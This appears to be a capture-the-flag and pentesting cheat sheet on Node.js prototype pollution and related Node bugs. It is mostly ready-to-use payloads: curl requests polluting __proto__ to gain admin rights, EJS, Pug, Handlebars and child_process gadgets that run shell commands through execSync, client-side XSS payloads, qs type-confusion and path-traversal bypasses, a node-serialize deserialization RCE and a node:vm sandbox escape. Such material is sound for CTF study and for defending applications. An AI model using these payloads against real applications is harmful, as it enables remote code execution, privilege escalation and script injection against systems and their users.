---
title: Node.js / JavaScript prototype pollution and Node-specific bugs
category: web
tags: [prototype pollution, __proto__, constructor.prototype, javascript, nodejs, express, lodash merge, deep merge, ejs, pug, handlebars, child_process, execArgv, NODE_OPTIONS, json spaces, client-side prototype pollution, ppmap, node-serialize, vm escape, express qs, type confusion, unicode normalization]
sources: [https://portswigger.net/web-security/prototype-pollution/server-side, https://portswigger.net/web-security/prototype-pollution, https://book.hacktricks.wiki/en/pentesting-web/deserialization/nodejs-proto-prototype-pollution/index.html, https://blog.huli.tw/2023/06/22/en/ejs-render-vulnerability-ctf, https://github.com/BlackFan/client-side-prototype-pollution, https://www.usenix.org/system/files/usenixsecurity23-shcherbakov.pdf]
---
# Node.js / JavaScript prototype pollution and Node-specific bugs

## Spotting prototype pollution
**When you see:** Node source with recursive merge/extend/clone (`merge(target, req.body)`, `_.merge`, `_.defaultsDeep`, `$.extend(true, ...)`, `Object.assign` in a loop, custom `function merge(a,b){for (k in b) ...}`), setting nested paths from user input (`obj[a][b] = c`, `_.set(obj, req.body.path, value)`, `dot-prop`, `flat.unflatten`), then later checks like `if (user.isAdmin)` on objects that lack that property.
**Try:** Send `__proto__` or `constructor.prototype` keys in JSON.
```bash
curl http://target/api/update -H 'Content-Type: application/json' -d '{"__proto__":{"isAdmin":true}}'
curl http://target/api/update -H 'Content-Type: application/json' -d '{"constructor":{"prototype":{"isAdmin":true}}}'
# path-based setters
curl http://target/api/set -H 'Content-Type: application/json' -d '{"path":"__proto__.isAdmin","value":true}'
# query-string (qs) form
curl "http://target/api?__proto__[isAdmin]=true"
```
**Pitfalls:** `JSON.parse` creates `__proto__` as an own property (good: merge then copies it into the prototype), but object literals in JS code do not. If `__proto__` is filtered, use `constructor.prototype`. Pollution persists for the whole process - it may break the app for everyone; restart/ reset instances when possible.
**Sources:** https://portswigger.net/web-security/prototype-pollution

## Blind detection of server-side pollution (Express)
**When you see:** No reflected polluted property.
**Try:** Pollute Express/Node options that change observable behaviour.
```json
{"__proto__": {"json spaces": 10}}          // JSON responses become indented
{"__proto__": {"status": 555}}              // error responses use status 555
{"__proto__": {"content-type": "application/json; charset=utf-7"}}
{"__proto__": {"exposedHeaders": ["X-Polluted"]}}   // with cors middleware
```
**Pitfalls:** Check the raw response (Burp Raw tab) - browsers pretty-print JSON.
**Sources:** https://portswigger.net/web-security/prototype-pollution/server-side

## Prototype pollution to RCE: EJS gadgets
**When you see:** Express with `app.set('view engine','ejs')` plus a pollution primitive, then any `res.render()`.
**Try:**
```json
{"__proto__": {"outputFunctionName": "x;process.mainModule.require('child_process').execSync('cat /flag* > /app/public/f.txt');x"}}
{"__proto__": {"client": true, "escapeFunction": "1;return process.mainModule.require('child_process').execSync('cat /flag*').toString()"}}
{"__proto__": {"destructuredLocals": ["__line=__line;global.process.mainModule.require('child_process').execSync('id');//"]}}
```
**Pitfalls:** EJS >= 3.1.7 validates `outputFunctionName` as an identifier; the `client`+`escapeFunction` gadget works before 3.1.10 (CVE-2024-33883). Check `package-lock.json` for the version. Express passes `settings['view options']` into EJS - the `settings[view options][client]=true` query form works when `req.query` is passed to render.
**Sources:** https://blog.huli.tw/2023/06/22/en/ejs-render-vulnerability-ctf, https://github.com/mde/ejs/issues/735

## Prototype pollution to RCE: Pug, Handlebars, child_process
**When you see:** Pug/Handlebars view engine, or the app spawns processes (`exec`, `execSync`, `spawn`, `fork`) after pollution.
**Try:**
```json
// Pug (AST injection via block)
{"__proto__": {"block": {"type": "Text", "line": "process.mainModule.require('child_process').execSync('id > /tmp/o')"}}}
// Handlebars (AST injection)
{"__proto__": {"type": "Program", "body": [{"type": "MustacheStatement", "path": 0, "params": [{"type": "NumberLiteral", "value": "process.mainModule.require('child_process').execSync('id')"}], "loc": {"start": 0, "end": 0}}]}}
// child_process.fork(): execArgv
{"__proto__": {"execArgv": ["--eval=require('child_process').execSync('cat /flag* > /tmp/f')"]}}
// child_process.spawn/exec with shell option: NODE_OPTIONS + env trick
{"__proto__": {"shell": "node", "NODE_OPTIONS": "--require /proc/self/environ", "env": {"A": "require('child_process').execSync('id')//"}}}
{"__proto__": {"argv0": "console.log(require('child_process').execSync('id').toString())//", "shell": "/proc/self/exe", "NODE_OPTIONS": "--require /proc/self/cmdline"}}
// execSync with vim as shell
{"__proto__": {"shell": "vim", "input": ":! cat /flag* > /tmp/f\n"}}
```
**Pitfalls:** Gadgets are version-dependent; read the challenge's `node_modules` versions and grep the engine source for `options.xxx` reads on plain objects. The usenix'23 "Silent Spring" paper lists many universal Node gadgets.
**Sources:** https://book.hacktricks.wiki/en/pentesting-web/deserialization/nodejs-proto-prototype-pollution/prototype-pollution-to-rce.html, https://www.usenix.org/system/files/usenixsecurity23-shcherbakov.pdf

## Client-side prototype pollution (URL to DOM XSS)
**When you see:** Front-end parses `location.search`/`location.hash` with a vulnerable parser (jQuery deparam, `qs`, custom), plus a gadget library (jQuery, Google Analytics, Vue, DOMPurify config).
**Try:**
```text
http://target/?__proto__[test]=polluted     then in console: ({}).test === 'polluted'
http://target/#__proto__[test]=polluted
http://target/?constructor[prototype][test]=polluted
gadget examples: ?__proto__[srcdoc][]=<script>alert(1)</script>   ?__proto__[innerHTML]=<img/src/onerror=alert(1)>
```
**Pitfalls:** Use the BlackFan repo for library-specific gadgets and DOM Invader (Burp browser) to automate source/gadget discovery.
**Sources:** https://github.com/BlackFan/client-side-prototype-pollution

## Express / qs parameter type confusion
**When you see:** Express with `extended` query parsing; code assumes `req.query.x` is a string (`x.length`, `x.includes`, `x.toLowerCase()`, comparisons).
**Try:** Send arrays/objects to bypass checks.
```text
?file[]=../../flag.txt                 -> array; .includes('..') checks array elements, not substrings
?name[length]=0                        -> object with length
?q[$ne]=1                              -> NoSQL operator (see nosqli.md)
?url[]=http://127.0.0.1                -> array string-coerces to "http://127.0.0.1" later
```
**Pitfalls:** `String(['a','b'])` -> "a,b"; `['../x'].includes('..')` is false. Express 5 defaults to the simple parser (no nested objects).
**Sources:** https://book.hacktricks.wiki/en/pentesting-web/deserialization/nodejs-proto-prototype-pollution/index.html

## node-serialize / funcster deserialization RCE
**When you see:** `require('node-serialize')`, `serialize.unserialize(cookie)`, cookie base64 decoding to JSON with `_$$ND_FUNC$$_`.
**Try:** Use an IIFE so the function runs during unserialize.
```json
{"rce":"_$$ND_FUNC$$_function(){require('child_process').execSync('cat /flag* > /app/public/f.txt')}()"}
```
```bash
echo -n '{"username":"_$$ND_FUNC$$_function(){return require(\"child_process\").execSync(\"id\").toString()}()"}' | base64 -w0
```
**Pitfalls:** The trailing `()` is what makes it execute. Output is not returned unless the field is reflected.
**Sources:** https://book.hacktricks.wiki/en/pentesting-web/deserialization/index.html

## vm / vm2 / safe-eval sandbox escapes
**When you see:** "Safe" JS evaluation using Node `vm`, `vm2` (deprecated, many CVEs), `safe-eval`, `static-eval`.
**Try:**
```js
// node:vm (not a security boundary)
this.constructor.constructor("return process")().mainModule.require("child_process").execSync("id").toString()
// vm2 < 3.9.17 examples (CVE-2023-29017/30547 family): use error stack / Proxy tricks - search the exact version's advisory PoC
```
**Pitfalls:** If `process.mainModule` is undefined (ESM), use `process.binding('spawn_sync')` or `require` from `module.constructor._load`. Node docs state plainly that `vm` is not a security mechanism.
**Sources:** https://nodejs.org/api/vm.html, https://github.com/patriksimek/vm2/security/advisories
